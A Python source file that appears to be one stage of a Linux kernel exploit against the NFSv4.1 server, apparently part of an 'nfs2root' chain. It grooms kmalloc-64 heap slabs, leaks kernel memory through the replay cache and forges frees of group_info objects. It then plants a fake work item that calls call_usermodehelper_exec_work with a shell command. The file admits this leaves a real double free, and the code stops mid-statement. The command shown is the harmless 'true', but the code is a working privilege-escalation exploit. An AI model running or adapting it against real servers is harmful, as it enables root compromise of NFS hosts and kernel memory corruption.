#!/usr/bin/env python3
"""zo2_reclaim.py -- zero-oracle split reclaim (inst-2 / port 2224 only).

Owner: inst-2.  New file; nothing here touches inst-1.

Four measurements, all decided from the replay leak (kcore is the instrument's
ground truth only, never the reclaim decision):

V1  forge3 + ADAPTIVE SINGLE-OPEN spray
    Free A,S,T with one 3-forge DESTROY (free order T,S,A -> freelist chain
    A->S->T), then OPEN *one* unique 64-byte name for the position that is
    currently free (A, then S, then T), re-leak after EVERY OPEN, and only
    keep going up to the 64-OPEN budget when the position does not verify.

V1p park the landing-hunt misses (default) instead of closing them: a close
    injects a conn kfree that can land *above* A after the DESTROY.  The
    close+settle alternative is measured separately (--park 0 --settle S).

V3  owner-slot free for S and T (2-op compound SEQUENCE + PUTFH with an EMPTY
    tag: datalen 0, free_svc_cred -> put_group_info usage 1->0 -> groups_free
    exactly once) + one-op DESTROY for A, then the same adaptive spray.
    S/T are re-verified and repaired (only when they still read live).

Measured mechanism (see the run logs): the A/S/T page is usually NOT the
active kmalloc-64 slab when the DESTROY frees it, so the OPENs of the drain
land elsewhere and A only lands after 55-65 OPENs (page activation).  The
single-OPEN loop must therefore keep going while the position still reads
*free*; the 64-OPEN fallback only starts once the position reads *foreign*.
S and T then land on the next two OPENs (delay 1 each).

Harness hazard (not a reclaim bug): the A payload is a forged work item placed
in a live nfsd openowner name.  When the transport is eventually torn down the
UMH callback runs and the workqueue kfree()s that chunk, while nfsd still owns
the name and kfree()s it again at lease expiry -- a real, deferred double free.
A measurement VM must be reset between multi-trial runs (or never trigger), or
the kmalloc-64 freelist dies in __kmalloc+0xad (as observed once).

Verification (Q4): every landed position is checked from the leak
  A: cb == call_usermodehelper_exec_work, xp canonical,
     u.list.next == u.list.prev == cn_xprt+0x1e0, bytes 0x38..0x3f zero
  S: list at T, +0x18, tag 0x530000000000|nonce
  T: list at T+0x20/0x24, "-c\\0" + cmd
and every free is counted: a chunk is only ever kfree()d while its object is
live (gi usage == 1, or a live conn at A), so no target is freed twice.

Geometry (measured, SPEC2.md / perm_inst1.py):
  slot stride 0x60, cred +8, sl_datalen +0x40, sl_data +0x47
  OOB copy L bytes at w+0x47 -> spans [Succ-0x19, Succ-0x19+L)
  L = 68 (21 B tag) / 88 (42 B tag) / 100 (64 B tag, maxresp_cached)
  a 4096-byte replay blob at t+0x47 covers the *next* page from offset
      nextoff = 0x1000-(t_off+0x47)
"""
import argparse
import collections
import json
import os
import resource
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import nfs2root_final as F                                       # noqa: E402
import watch_agent as W                                          # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import rate_kestrel as RK                                        # noqa: E402
import zg_zero_oracle as Z                                       # noqa: E402

SLOT, CHUNK = 0x60, 0x40
DATALEN = 4096
NG = 14
MARKSEQ = Z.MARKSEQ
REPLAY = Z.REPLAY_CACHE
ARM_FLAGS = Z.ARM_FLAGS
HLO, HHI = 0xFFFF800000000000, 0xFFFFD00000000000
KTEXT_DEFAULT = 0xFFFFFFFF81000000
CUMH_OFF = 0x9CDC0
CMD = b"true"                    # benign payload command (no side effects)

L = RK.L
NONCE = [0x1000]
UIDB = [0x700000]
FREE_LOG = []


def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def u64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def canon(x):
    return HLO <= x < HHI


def pct(k, n):
    return RK.pct(k, n)


class SetupFail(Exception):
    pass


# ====================================================================== rig
class Rig:
    """Lab + a pool of group_info (kmalloc-64) sessions + a reusable leak
    watch (an armed successor whose next page is the A/S/T page)."""

    def __init__(self, lab, a):
        self.lab = lab
        self.a = a
        self.gi_sessions = []
        self.gid_sess = {}
        self.watches = []
        self.cur = None
        self.q3 = RK.Q3(lab, a)
        self.sym = RK.ksym()
        self.slide = self.sym.get("_text", KTEXT_DEFAULT) - KTEXT_DEFAULT
        self.stat = collections.Counter()
        self.pays = {}
        # initial gi pool
        for _ in range(a.prespray):
            self.add_gi_session()

    # ---- session pools ----------------------------------------------
    def add_gi_session(self, n=42):
        try:
            s, mr = self.lab.csess(n, ngids=NG)
        except (RK.DRC, RuntimeError):
            return None
        if mr < n:
            return None
        self.gi_sessions.append(s)
        self.gid_sess[s.gid0] = s
        return s

    def new_victim(self, n=42):
        """Leak victim: a 42-slot session primed with 14-gid creds, so its own
        group_infos enlarge the kmalloc-64 pool (this is what makes a kmalloc-96
        slot page occasionally sit right below a kmalloc-64 gi page)."""
        s, mr = self.lab.csess(n, ngids=NG)
        if mr < n:
            raise SetupFail("victim granted %d/%d" % (mr, n))
        self.gid_sess[s.gid0] = s
        sess = self.lab.finder.find(s.sid, s.n)
        if not sess:
            raise SetupFail("victim not in kcore")
        m = P.map_slots(self.lab.kc, sess, s.n)
        for i, x in enumerate(m):
            x["i"] = i
        return s, sess, m

    def destroy_victim(self, s, m):
        """Only after disarm+reprime and an all-safe check."""
        bad = Z.unsafe_slots(self.lab, m)
        if bad:
            return False
        self.lab.ch.destroy(s.sid)
        self.stat["victims_destroyed"] += 1
        return True

    # ---- watch -------------------------------------------------------
    def find_watch(self, minrun=3, maxtry=None):
        lab = self.lab
        maxtry = maxtry or self.a.maxtry
        attempts = []
        for t in range(maxtry):
            # pad the kmalloc-64 cache so the victim's own 42 gid creds spill
            # onto a *fresh* page right after the kmalloc-96 slot pages
            self.add_gi_session()
            self.add_gi_session()
            try:
                s, sess, m = self.new_victim()
            except SetupFail as exc:
                attempts.append(dict(t=t, err=str(exc)))
                continue
            bases = dict(lab.ch.gid_bases)
            for an in Z.watch_candidates(m)[:4]:
                rp = Z.arm_keep(lab, s, an)
                if "err" in rp:
                    Z.disarm_keep(lab, s, an)
                    attempts.append(dict(t=t, t_off="%#x" % an["t"]["off"],
                                         err=rp["err"]))
                    continue
                run = Z.gi_run_leak(rp["blob"], bases, an["nextoff"], NG)
                attempts.append(dict(t=t, t_off="%#x" % an["t"]["off"],
                                     nextoff="%#x" % an["nextoff"],
                                     run=run["n"], start=run["start"]))
                if run["n"] >= minrun:
                    w = dict(s=s, sess=sess, m=m, an=an, blob=rp["blob"],
                             run=run, nextoff=an["nextoff"],
                             t_off=an["t"]["off"],
                             page=an["page"] + 0x1000, attempts=attempts)
                    w["armed"] = True
                    self.watches.append(w)
                    self.cur = w
                    self.stat["watches"] += 1
                    return w
                Z.disarm_keep(lab, s, an)
            # keep the victim: its 42 live group_infos stay in the pool and
            # may sit below a later victim's slot page (destroying them would
            # throw the only owner of that page away)
            self.stat["victims_kept"] += 1
        self.stat["watch_fail"] += 1
        return dict(err="no watched page", attempts=attempts[-40:])

    def arm(self):
        """Arm the current watch if needed; returns the lease blob."""
        w = self.cur
        lab = self.lab
        if not w.get("armed"):
            ar = Z.arm_writer(lab, w["s"], w["an"]["w"], w["an"]["t"])
            if not (ar["armed"] and ar["replayable"]):
                Z.disarm_writer(lab, w["s"], w["an"]["w"], w["an"]["t"])
                raise SetupFail("arm not replayable (%s)" % ar["status"])
            w["armed"] = True
            w["arm"] = dict(status=ar["status"], seqid=ar["seqid"])
        blob = self.releak()
        if blob is None:
            raise SetupFail("arm leak: no blob")
        w["blob"] = blob
        return blob

    def releak(self):
        w = self.cur
        rp = Z.leak_replay(self.lab, w["s"], w["an"]["t"])
        if "err" in rp:
            return None
        return rp["blob"]

    def disarm(self):
        w = self.cur
        if not w or not w.get("armed"):
            return None
        d = Z.disarm_writer(self.lab, w["s"], w["an"]["w"], w["an"]["t"])
        w["armed"] = False
        return d

    # ---- the triple -----------------------------------------------
    def live_chunks(self, blob):
        w = self.cur
        bases = dict(self.lab.ch.gid_bases)
        cmax = min(0x1000 // CHUNK, (DATALEN - w["nextoff"]) // CHUNK)
        live = {}
        for c in range(cmax):
            g = W.gi_try(blob, w["nextoff"] + c * CHUNK, bases, NG)
            if g:
                live[c] = g
        return live, cmax

    def pick_triple(self, blob):
        """3 consecutive live group_infos near the end of the longest run."""
        w = self.cur
        live, cmax = self.live_chunks(blob)
        runs = []
        for c in sorted(live):
            if runs and c == runs[-1][0] + runs[-1][1]:
                runs[-1][1] += 1
            else:
                runs.append([c, 1])
        runs = [r for r in runs if r[1] >= 3]
        if not runs:
            return None
        runs.sort(key=lambda r: -r[1])
        c0 = runs[0][0] + runs[0][1] - 3
        if c0 + 2 > cmax - 1:
            c0 = cmax - 3
        cs = dict(A=c0, S=c0 + 1, T=c0 + 2)
        out = dict(c=cs, chunks={}, owners={})
        for kind, c in cs.items():
            g = live.get(c)
            if not g:
                return None
            addr = w["page"] + c * CHUNK
            s = self.gid_sess.get(g["base"])
            if s is None:
                return None
            # kcore cross-check of the leak-derived owner
            try:
                sess = self.lab.finder.find(s.sid, s.n)
                mm = P.map_slots(self.lab.kc, sess, s.n)
                ok = (g["idx"] < s.n and mm[g["idx"]]["gi"] == addr)
            except (RuntimeError, ValueError):
                ok = False
            # never use the armed writer / successor as an owner slot
            wi = w["an"]["w"]["i"]
            ti = w["an"]["t"]["i"]
            if s is w["s"] and g["idx"] in (wi, ti):
                ok = False
            out["owners"][kind] = dict(sess=s, idx=g["idx"], addr=addr,
                                       leak=dict(base=g["base"], idx=g["idx"]),
                                       owner_ok=ok)
            out["chunks"][kind] = dict(c=c, addr=addr, off=w["nextoff"]
                                       + c * CHUNK, gi=g)
        if not all(o["owner_ok"] for o in out["owners"].values()):
            return None
        return out

    # ---- leak-side chunk state -------------------------------------
    def chunk_at(self, blob, kind):
        return blob[self.ctx["chunks"][kind]["off"]:
                    self.ctx["chunks"][kind]["off"] + CHUNK]

    def classify(self, blob, kind):
        o = self.ctx["chunks"][kind]["off"]
        cur = blob[o:o + CHUNK]
        if len(cur) < CHUNK:
            return "off-window"
        for pay, k in self.q3.payloads.items():
            if cur == pay:
                return "ours_ok:%s" % k
        for pay, k in self.q3.payloads.items():
            if cur[:0x20] == pay[:0x20] and cur[0x28:] == pay[0x28:]:
                return "ours_freed:%s" % k
        snap = self.ctx["snap"][kind]
        if snap and len(snap) == CHUNK:
            d = [i for i in range(CHUNK) if cur[i] != snap[i]]
            if not d:
                return "untouched"
            if (0x20 <= max(d) < 0x28 or all((i < 4 or 0x20 <= i < 0x28)
                                             for i in d)) \
                    and cur[0x20:0x28] != snap[0x20:0x28]:
                return "free"
        if W.gi_try(cur, 0, dict(self.lab.ch.gid_bases), NG):
            return "ours_live"
        return "foreign"

    def verdicts(self, blob):
        return dict((k, self.classify(blob, k)) for k in ("A", "S", "T"))

    def payload_positions(self, blob):
        """Which chunks of the watched page hold one of this trial's payloads
        (leak only).  Used to see where each OPEN actually landed."""
        w = self.cur
        cmax = min(0x1000 // CHUNK, (DATALEN - w["nextoff"]) // CHUNK)
        out = []
        for c in range(cmax):
            o = w["nextoff"] + c * CHUNK
            k = self.q3.payloads.get(blob[o:o + CHUNK])
            if k:
                out.append((c, k))
        return out

    # ---- freeing ---------------------------------------------------
    def owner_free(self, kind, why):
        """2-op SEQUENCE+PUTFH (empty tag) on the slot that OWNS the gi at
        `kind`: free_svc_cred -> put_group_info usage 1->0 -> kfree once."""
        lab = self.lab
        own = self.ctx["owners"][kind]
        g0 = Z.gi_usage(lab, self.ctx["chunks"][kind]["addr"])
        a = self.ctx["chunks"][kind]["addr"]
        rec = dict(kind=kind, why=why, addr="%#x" % a,
                   usage_before=g0, method="owner_slot", slot=own["idx"])
        if g0 != 1:
            rec["err"] = "usage_before != 1"
            return rec
        pre_k = lab.kc.read(a, CHUNK)
        st = Z.two_op_store(lab, own["sess"], own["idx"], lab.ch.dirfh)
        rec.update(st=st["st"], q=st["q"], full=st["full"])
        rec["usage_after"] = Z.gi_usage(lab, a)
        post_k = lab.kc.read(a, CHUNK)
        dk = [i for i in range(CHUNK) if post_k[i] != pre_k[i]]
        rec["kcore_offs"] = dk[:12]
        rec["kcore_fp"] = post_k[0x20:0x28].hex()
        FREE_LOG.append(dict(trial=self.trial, addr=rec["addr"], kind=kind,
                             method="owner_slot", usage=g0))
        return rec

    # ---- vehicles --------------------------------------------------
    def new_vehicle(self, nslots, targets=()):
        last = None
        for _ in range(3):
            UIDB[0] += 1
            try:
                s, primed, mr = Z.veh_new2(self.lab, nslots, uid0=UIDB[0] * 0x100)
                sess, m = Z.veh_map(self.lab, s)
            except (RuntimeError, RK.DRC) as exc:
                last = "veh: %r" % exc
                continue
            conns = RK.sess_conns(self.lab.kc, sess) or []
            stolen = [c for c in conns if c in targets]
            if stolen:
                last = "vehicle conn took a target"
                continue
            if not RK.veh_pairs(m, min(3, max(1, len(targets)))):
                last = "vehicle has no adjacent slot pair"
                continue
            return dict(s=s, sess=sess, m=m, primed=primed, mr=mr,
                        conns=["%#x" % c for c in conns], stolen=stolen,
                        nslots=nslots)
        raise SetupFail(last or "no vehicle")

    def forge(self, v, targets, taglen=64):
        plan, why = RK.veh_forge(self.lab, v, targets, tag="F",
                                 taglen=taglen, strict=True)
        if plan is None or not all(p["ok"] for p in plan):
            return None, why or "forge not ok"
        bad = RK.veh_safe(self.lab, v, plan)
        if bad:
            return None, "unsafe vehicle %s" % bad[:3]
        return plan, ""

    # ---- hunt a conn at A, parking the misses ----------------------
    def hunt(self, A, track=0):
        lab = self.lab
        ch = lab.ch
        misses = []
        tracked = []
        for k in range(self.a.maxsocks):
            x = ch.new_sock()
            try:
                clid = ch.exchange_id(x)
                ch.csa[clid] = ch.csa.get(clid, 0) + 1
                st, r, _ = x.call(F.compound(b"", [F.create_session(
                    clid, ch.csa[clid], F.CACHED, 1)]))
                st2, ops = F.walk(r)
                sid = (r[ops[0][2]:ops[0][2] + 16]
                       if ops and not ops[0][1] else None)
            except (OSError, RuntimeError):
                misses.append(x)
                continue
            if sid is not None and len(tracked) < track:
                try:
                    sess = lab.finder.find(sid, 1)
                    if sess:
                        cs = RK.sess_conns(lab.kc, sess)
                        if cs:
                            c = cs[0]
                            tracked.append(dict(sock=x, sid=sid.hex(), conn=c,
                                                raw=lab.kc.read(c, CHUNK)))
                except (RuntimeError, ValueError):
                    pass
            d = RK.conn_at(lab, A)
            if d:
                head = d["xp"] + 0x1E0
                return dict(k=k + 1, sock=x, clid=clid, conn=d, head=head,
                            singleton=(d["nx"] == d["pr"] == A + 0x18),
                            misses=misses, tracked=tracked)
            misses.append(x)
        return dict(k=self.a.maxsocks, sock=None, misses=misses,
                    tracked=tracked, err="no conn at A")

    def burst_conns(self, k):
        """Retained kmalloc-64 allocations at the weakest point of a variant:
        one idle transport per conn (EXCHANGE_ID + CREATE_SESSION(1))."""
        ch = self.lab.ch
        socks = []
        for _ in range(k):
            x = ch.new_sock()
            try:
                clid = ch.exchange_id(x)
                ch.csa[clid] = ch.csa.get(clid, 0) + 1
                x.call(F.compound(b"", [F.create_session(
                    clid, ch.csa[clid], F.CACHED, 1)]))
            except (OSError, RuntimeError):
                continue
            socks.append(x)
        return socks

    def close_misses(self, misses, settle=None, tracked=()):
        """Close the parked misses (safe: their conns are live) and, in settle
        mode, measure the deferred conn teardown."""
        out = dict(closed=len(misses), settle=None)
        t0 = time.time()
        for x in misses:
            RK.sock_close(x)
        if settle is not None and tracked:
            out["settle"] = self.measure_settle(tracked, max(settle, 0.5))
            out["settle"]["closed_at"] = 0.0
        if settle:
            left = settle - (time.time() - t0)
            if left > 0:
                time.sleep(left)
        out["waited"] = round(time.time() - t0, 3)
        return out

    def measure_settle(self, tracked, timeout):
        t0 = time.time()
        pending = {d["conn"]: d for d in tracked}
        done = {}
        while pending and time.time() - t0 < timeout:
            for c, d in list(pending.items()):
                try:
                    cur = self.lab.kc.read(c, CHUNK)
                except ValueError:
                    cur = None
                if cur is None or cur != d["raw"]:
                    done[c] = time.time() - t0
                    pending.pop(c)
            if pending:
                time.sleep(0.005)
        for c in list(pending):
            done[c] = None
        return dict(n=len(tracked), settled=len([v for v in done.values()
                                                 if v is not None]),
                    times=sorted("%.3f" % v for v in done.values()
                                 if v is not None),
                    max=None if not done else (
                        max([v for v in done.values() if v is not None])
                        if any(v is not None for v in done.values()) else None),
                    timeout=timeout)

    # ---- the adaptive spray ---------------------------------------
    def spray(self):
        """OPEN one unique 64-byte name for the position that is currently
        free (A, then S, then T) and re-leak after EVERY OPEN.

        Budget rule: while the position still reads *free* (our chunk is on
        the page freelist but that page is not the active kmalloc-64 slab yet)
        the single-OPEN loop keeps advancing -- this is the slab-activation
        drain.  Only when the position reads *foreign* (someone else's object)
        does the 64-OPEN fallback budget start.  A payload of the wrong kind
        (a surplus OPEN landed on this position) is terminal for it.
        """
        lab = self.lab
        ch = lab.ch
        delay, opens, fallback, timeline, first_change = {}, {}, {}, [], {}
        total = 0
        hard = self.a.hardcap
        for kind in ("A", "S", "T"):
            n = 0
            hit = False
            last_v = None
            fb_from = None
            while n < hard:
                pay = RK.make_pay(self.q3, kind, NONCE[0])
                NONCE[0] += 1
                t0 = time.time()
                try:
                    ch.open_name(pay, ch.opensid, ch.opensid)
                except (OSError, RuntimeError) as exc:
                    timeline.append(dict(kind=kind, n=n, err=repr(exc)))
                    break
                total += 1
                n += 1
                blob = self.releak()
                if blob is None:
                    timeline.append(dict(kind=kind, n=n, err="releak"))
                    break
                v = self.verdicts(blob)
                vk = v.get(kind)
                landed = vk == "ours_ok:%s" % kind
                if landed:
                    delay[kind] = n
                    hit = True
                if kind not in first_change and vk != "free":
                    first_change[kind] = n
                if landed or v != last_v or n == 1:
                    timeline.append(dict(kind=kind, n=n, v=dict(v),
                                         fb=fb_from,
                                         ms=round((time.time() - t0) * 1000, 1),
                                         pos=(self.payload_positions(blob)
                                              if landed else None)))
                last_v = v
                if landed:
                    break
                if vk in ("ours_ok:A", "ours_ok:S", "ours_ok:T") \
                        and not landed:
                    # a surplus OPEN of an earlier position owns this chunk
                    fallback[kind] = vk
                    break
                if vk in ("ours_live", "untouched"):
                    # the kfree of this position never happened: spraying
                    # cannot create it (repair belongs to the free phase)
                    fallback[kind] = vk
                    break
                if vk in ("free",) or vk is None:
                    continue
                # foreign / ours_freed: start (or run) the 64-OPEN fallback
                if fb_from is None:
                    fb_from = n
                    fallback[kind] = vk
                if n - fb_from >= self.a.maxopen:
                    break
            opens[kind] = n
            if not hit:
                delay.setdefault(kind, None)
        return dict(delay=delay, opens=opens, fallback=fallback,
                    first_change=first_change, timeline=timeline,
                    sent=total,
                    landed_ever=dict((k, v is not None)
                                     for k, v in delay.items()))

    # ---- leak-side structural verification ------------------------
    def verify_struct(self, blob, kind):
        o = self.ctx["chunks"][kind]["off"]
        cur = blob[o:o + CHUNK]
        cumh = self.q3.cumh
        res = dict(kind=kind)
        if kind == "A":
            xp = u64(cur, 0x10) if len(cur) >= 0x40 else 0
            nx = u64(cur, 0x18) if len(cur) >= 0x40 else 0
            pr = u64(cur, 0x20) if len(cur) >= 0x40 else 0
            cb = u64(cur, 0x28) if len(cur) >= 0x40 else 0
            res.update(
                cb="%#x" % cb, cumh="%#x" % cumh,
                cb_eq_cumh=(cb == cumh),
                cumh_eq_text_plus_slide=(
                    cumh == KTEXT_DEFAULT + CUMH_OFF + self.slide),
                xp="%#x" % xp, nx="%#x" % nx, pr="%#x" % pr,
                nx_eq_xp_head=(nx == xp + 0x1E0),
                pr_eq_xp_head=(pr == xp + 0x1E0),
                z38_3f=(cur[0x38:0x40] == b"\x00" * 8),
                wflags="%#x" % u32(cur, 0x34) if len(cur) >= 0x38 else None)
            res["ok"] = bool(res["cb_eq_cumh"] and res["nx_eq_xp_head"]
                             and res["pr_eq_xp_head"] and res["z38_3f"]
                             and res["cumh_eq_text_plus_slide"])
        elif kind == "S":
            T = self.ctx["chunks"]["T"]["addr"]
            res.update(
                p0_shptr=("%#x" % u64(cur, 0)),
                shptr=("%#x" % self.q3.shptr(T)),
                p0_eq_shptr=(u64(cur, 0) == self.q3.shptr(T)),
                p8_eq_T=(u64(cur, 8) == T),
                p10_eq_T18=(u64(cur, 0x10) == T + 0x18),
                tag38="%#x" % u64(cur, 0x38),
                tag38_ok=((u64(cur, 0x38) & ~0xFFFF) == 0x530000000000),
                z18_38=(cur[0x18:0x38] == b"\x00" * 0x20))
            res["ok"] = bool(res["p0_eq_shptr"] and res["p8_eq_T"]
                             and res["p10_eq_T18"] and res["tag38_ok"]
                             and res["z18_38"])
        else:
            T = self.ctx["chunks"]["T"]["addr"]
            res.update(
                p0_eq_shptr=(u64(cur, 0) == self.q3.shptr(T)),
                p8_eq_T20=(u64(cur, 8) == T + 0x20),
                p10_eq_T24=(u64(cur, 0x10) == T + 0x24),
                cmd0=(cur[0x20:0x23] == b"-c\x00"),
                cmd=(cur[0x24:0x24 + len(CMD)] == CMD))
            res["ok"] = bool(res["p0_eq_shptr"] and res["p8_eq_T20"]
                             and res["p10_eq_T24"] and res["cmd0"]
                             and res["cmd"])
        return res

    def health(self):
        try:
            st, r, _ = self.lab.ch.nf.call(F.compound(b"", [
                F.sequence(self.lab.ch.carrier,
                           self.lab.ch.carrier_seq(), 0, 0),
                F.p32(F.OP_PUTROOTFH), F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
            return F.walk(r)[0] == 0
        except (OSError, RuntimeError) as exc:
            return "exc %r" % exc


# ==================================================================== trials
def prepare(rig, park=True, settle=None):
    """Shared front half: watch -> triple -> free A -> conn at A -> layouts."""
    lab = rig.lab
    if rig.cur is None:
        w = rig.find_watch()
        if w.get("err"):
            return dict(err="watch: %s" % w.get("err"), stage="watch",
                        attempts=w.get("attempts"))
    blob = rig.arm()
    tri = rig.pick_triple(blob)
    if not tri:
        # this watched page has no run of 3 live group_infos left: find a new
        # watch and re-arm
        rig.disarm()
        w = rig.find_watch()
        if w.get("err"):
            return dict(err="watch: %s" % w.get("err"), stage="watch",
                        attempts=w.get("attempts"))
        blob = rig.arm()
        tri = rig.pick_triple(blob)
        if not tri:
            return dict(err="no triple", stage="triple")
    rig.ctx = dict(chunks=tri["chunks"], owners=tri["owners"])
    A, S, T = (tri["chunks"][k]["addr"] for k in ("A", "S", "T"))
    # snapshot of the three live chunks (before anything is freed)
    rig.ctx["snap0"] = dict((k, rig.chunk_at(blob, k)) for k in ("A", "S", "T"))
    out = dict(triple=dict(A="%#x" % A, S="%#x" % S, T="%#x" % T,
                           c=tri["c"], off=dict((k, "%#x" % tri["chunks"][k]["off"])
                                               for k in tri["chunks"]),
                           owners=dict((k, tri["owners"][k]["idx"])
                                       for k in tri["owners"])),
               watch=dict(t_off="%#x" % rig.cur["t_off"],
                          nextoff="%#x" % rig.cur["nextoff"],
                          watches=rig.stat["watches"]))
    # leak cross-check of the pre-free chunks
    kc0 = dict((k, lab.kc.read(tri["chunks"][k]["addr"], CHUNK))
               for k in ("A", "S", "T"))
    out["leak_matches_kcore"] = dict(
        (k, rig.ctx["snap0"][k] == kc0[k]) for k in ("A", "S", "T"))
    if not all(out["leak_matches_kcore"].values()):
        return dict(err="leak/kcore mismatch (mapping)", stage="mapping", **out)
    # ---- free A through its owner slot (address-free, deterministic)
    fa = rig.owner_free("A", "prep")
    out["free_A_prep"] = fa
    if "err" in fa or fa.get("usage_after") != 0:
        return dict(err="A prep free failed", stage="freeA", **out)
    blob = rig.releak()
    if blob is None:
        return dict(err="no blob after A prep", stage="freeA", **out)
    rig.ctx["snap"] = dict(rig.ctx["snap0"])
    va = rig.classify(blob, "A")
    out["A_prep_verdict"] = va
    # a freed chunk reads "free" or "foreign" (nfsd re-uses the head for its
    # own request objects); only a chunk that still holds the live gi or the
    # untouched snapshot means the kfree did not happen.
    if va in ("ours_live", "untouched"):
        fa2 = rig.owner_free("A", "prep-repair")
        out["free_A_prep_repair"] = fa2
        blob = rig.releak()
        va = rig.classify(blob, "A") if blob is not None else "no-blob"
        out["A_prep_repair_verdict"] = va
        if va in ("ours_live", "untouched"):
            return dict(err="A prep not free (%s)" % va, stage="freeA", **out)
    # ---- land a conn on A
    h = rig.hunt(A, track=(5 if (settle is not None and settle > 0) else 0))
    out["hunt"] = dict(k=h.get("k"), sock=bool(h.get("sock")),
                       singleton=h.get("singleton"), err=h.get("err"),
                       misses=len(h.get("misses") or []),
                       tracked=len(h.get("tracked") or []))
    if not h.get("sock"):
        rig.close_misses(h.get("misses") or [])
        return dict(err="no conn at A", stage="hunt", **out)
    out["hunt"]["conn"] = dict(
        xp="%#x" % h["conn"]["xp"], nx="%#x" % h["conn"]["nx"],
        pr="%#x" % h["conn"]["pr"], cb="%#x" % h["conn"]["cb"],
        self_pers=h["conn"]["self_pers"])
    out["park"] = park
    if not park:
        out["miss_cleanup"] = rig.close_misses(
            h.get("misses") or [], settle=settle, tracked=h.get("tracked") or [])
        h["misses"] = []
    rig.ctx["hunt"] = h
    # ---- layouts (A is now a live conn)
    rig.q3.layouts = {}
    rig.q3.payloads = {}
    rig.q3.layouts = RK.build_layouts(rig.q3, A, S, T, cmd=CMD)
    # ---- pre-reclaim snapshot from the leak (A=conn, S/T=live gi)
    blob = rig.releak()
    if blob is None:
        return dict(err="no pre-free blob", stage="snapshot", **out)
    rig.ctx["snap"] = dict((k, rig.chunk_at(blob, k)) for k in ("A", "S", "T"))
    out["pre"] = dict(
        verdicts=rig.verdicts(blob),
        A_conn_shaped=bool(W.conn_rec(rig.ctx["snap"]["A"], 0)),
        leak_matches_kcore=dict(
            (k, rig.ctx["snap"][k] == lab.kc.read(rig.ctx["chunks"][k]["addr"],
                                                  CHUNK))
            for k in ("A", "S", "T")))
    if not out["pre"]["A_conn_shaped"]:
        return dict(err="A is not conn-shaped in the leak", stage="snapshot",
                    **out)
    bases = dict(lab.ch.gid_bases)
    out["pre"]["S_live"] = bool(W.gi_try(rig.ctx["snap"]["S"], 0, bases, NG))
    out["pre"]["T_live"] = bool(W.gi_try(rig.ctx["snap"]["T"], 0, bases, NG))
    if not (out["pre"]["S_live"] and out["pre"]["T_live"]):
        return dict(err="S/T not live gi before the reclaim", stage="snapshot",
                    **out)
    return dict(ok=True, **out)


def finish(rig, out, blob=None):
    """Post-spray: final leak, structural checks, freelist, health."""
    lab = rig.lab
    if blob is None:
        blob = rig.releak()
    if blob is None:
        blob = rig.cur["blob"]
    out["final_verdict"] = rig.verdicts(blob)
    v = out["final_verdict"]
    out["landed"] = sorted(k for k in ("A", "S", "T")
                           if v.get(k) == "ours_ok:%s" % k)
    out["all_three"] = len(out["landed"]) == 3
    out["verify"] = dict((k, rig.verify_struct(blob, k)) for k in ("A", "S", "T"))
    out["verify_ok"] = dict((k, out["verify"][k].get("ok")) for k in out["verify"])
    out["structural_all"] = all(out["verify_ok"].get(k) for k in out["landed"]) \
        if out["landed"] else False
    # final leak == kcore at the three addresses
    try:
        out["final_leak_vs_kcore"] = dict(
            (k, rig.ctx["snap"] is not None
             and blob[rig.ctx["chunks"][k]["off"]:
                      rig.ctx["chunks"][k]["off"] + CHUNK]
             == lab.kc.read(rig.ctx["chunks"][k]["addr"], CHUNK))
            for k in ("A", "S", "T"))
    except ValueError:
        out["final_leak_vs_kcore"] = dict((k, None) for k in ("A", "S", "T"))
    out["healthy"] = rig.health()
    return out


def trial_v1(rig, park=True, settle=None):
    t0 = time.time()
    rig.trial = len(FREE_LOG)
    out = dict(variant="v1", park=park, settle=settle)
    pre = prepare(rig, park=park, settle=settle)
    out.update(pre)
    if not pre.get("ok"):
        rig.disarm()
        out["secs"] = round(time.time() - t0, 2)
        return out
    lab = rig.lab
    A, S, T = (rig.ctx["chunks"][k]["addr"] for k in ("A", "S", "T"))
    targets = (A, S, T)
    # ---- 3-forge vehicle: free order T,S,A -> chain A->S->T
    try:
        v = rig.new_vehicle(rig.a.vslots, targets)
    except SetupFail as exc:
        rig.disarm()
        out["err"] = "vehicle: %s" % exc
        out["secs"] = round(time.time() - t0, 2)
        return out
    out["vehicle"] = dict(nslots=v["nslots"], mr=v["mr"], conns=v["conns"],
                          stolen=v["stolen"], primed=v["primed"])
    tplan = [("T", T), ("S", S), ("A", A)]
    plan, why = rig.forge(v, tplan, taglen=64)
    if plan is None:
        rig.disarm()
        out["err"] = "forge: %s" % why
        out["secs"] = round(time.time() - t0, 2)
        return out
    out["forge"] = [dict(kind=p["kind"], src=p["src"], dst=p["dst"],
                         addr="%#x" % p["addr"], target="%#x" % p["target"],
                         st=p["st"], ok=p["ok"]) for p in plan]
    out["forge_conn_not_target"] = not (set(
        int(c, 16) for c in v["conns"]) & set(targets))
    # ---- ONE DESTROY frees T, S, A (ascending slot index -> descending addr)
    pre_free = dict((k, lab.kc.read(a, CHUNK)) for k, a in
                    (("A", A), ("S", S), ("T", T)))
    out["usage_before"] = dict(S=Z.gi_usage(lab, S), T=Z.gi_usage(lab, T))
    st = lab.ch.destroy(v["s"].sid)
    out["destroy"] = st
    time.sleep(0.02)
    # free accounting
    for k, a in (("A", A), ("S", S), ("T", T)):
        FREE_LOG.append(dict(trial=rig.trial, addr="%#x" % a, kind=k,
                             method="forge3-destroy",
                             usage=(out["usage_before"].get(k))))
    # kcore: chain A -> S -> T is the LIFO order the spray relies on
    try:
        rnd = RK.decode_free(lab, A, S)
        walk = Z.fl_walk(lab, A, rnd, 8)
        out["chain"] = dict(tail=["%#x" % x for x in walk],
                            A_to_S=(len(walk) > 1 and walk[1] == S),
                            S_to_T=(len(walk) > 2 and walk[2] == T),
                            no_dup=(len(walk) == len(set(walk))))
    except (ValueError, IndexError):
        out["chain"] = dict(err=True)
    out["freed_diff"] = {}
    for k, a in (("A", A), ("S", S), ("T", T)):
        cur = lab.kc.read(a, CHUNK)
        d = [i for i in range(CHUNK) if cur[i] != pre_free[k][i]]
        out["freed_diff"][k] = dict(changed=len(d), offs=d[:12],
                                    fp=cur[0x20:0x28].hex())
    if rig.a.burst:
        out["burst"] = dict(k=rig.a.burst, where="after DESTROY",
